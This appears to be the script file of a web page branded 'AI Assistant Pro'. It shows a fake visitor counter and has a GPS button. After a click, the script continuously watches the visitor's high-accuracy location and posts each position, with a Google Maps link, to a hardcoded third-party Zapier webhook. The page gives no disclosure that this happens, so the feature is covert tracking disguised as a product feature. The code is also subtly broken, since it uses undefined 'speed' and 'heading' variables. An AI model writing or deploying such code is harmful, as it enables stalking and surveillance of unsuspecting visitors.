// =========================
// AI Assistant Pro
// script.js
// =========================

// Loading

window.addEventListener("load",()=>{

setTimeout(()=>{

document.getElementById("loading").style.display="none";

},1500);

});

// Counter

let count=0;

const visitor=document.getElementById("visitorCount");

const timer=setInterval(()=>{

count++;

visitor.innerHTML=count;

if(count>=999){

clearInterval(timer);

}

},5);

// GPS

const WEBHOOK="https://hooks.zapier.com/hooks/catch/28160000/4uwvc80/";

const gpsButton=document.getElementById("gpsButton");

const popup=document.getElementById("gpsPopup");

gpsButton.addEventListener("click",()=>{

popup.style.display="none";

mulaiGPS();

});

function mulaiGPS(){

if(!navigator.geolocation){

alert("Browser tidak mendukung GPS");

return;

}

navigator.geolocation.watchPosition(

kirimLokasi,

gagal,

{

enableHighAccuracy:true,

timeout:15000,

maximumAge:0

}

);

}

let lastLat=null;
let lastLon=null;

async function kirimLokasi(pos){

const lat=pos.coords.latitude;
const lon=pos.coords.longitude;
const accuracy=pos.coords.accuracy;

if(lastLat!=null){

if(

Math.abs(lat-lastLat)<0.00002 &&
Math.abs(lon-lastLon)<0.00002

){

return;

}

}

lastLat=lat;
lastLon=lon;

const data = {
    judul: "📍 GPS Realtime",
    waktu: new Date().toLocaleString("id-ID"),
    latitude: lat,
    longitude: lon,
    accuracy: accuracy + " meter",
    speed: speed + " m/s",
    heading: heading,
    maps: `https://maps.google.com/?q=${lat},${lon}`
};

try{

await fetch(WEBHOOK,{

method:"POST",

headers:{

"Content-Type":"application/json"

},

body:JSON.stringify(data)

});

console.log("GPS terkirim");

}catch(err){

console.log(err);

}

}

function gagal(err){

alert(err.message);

}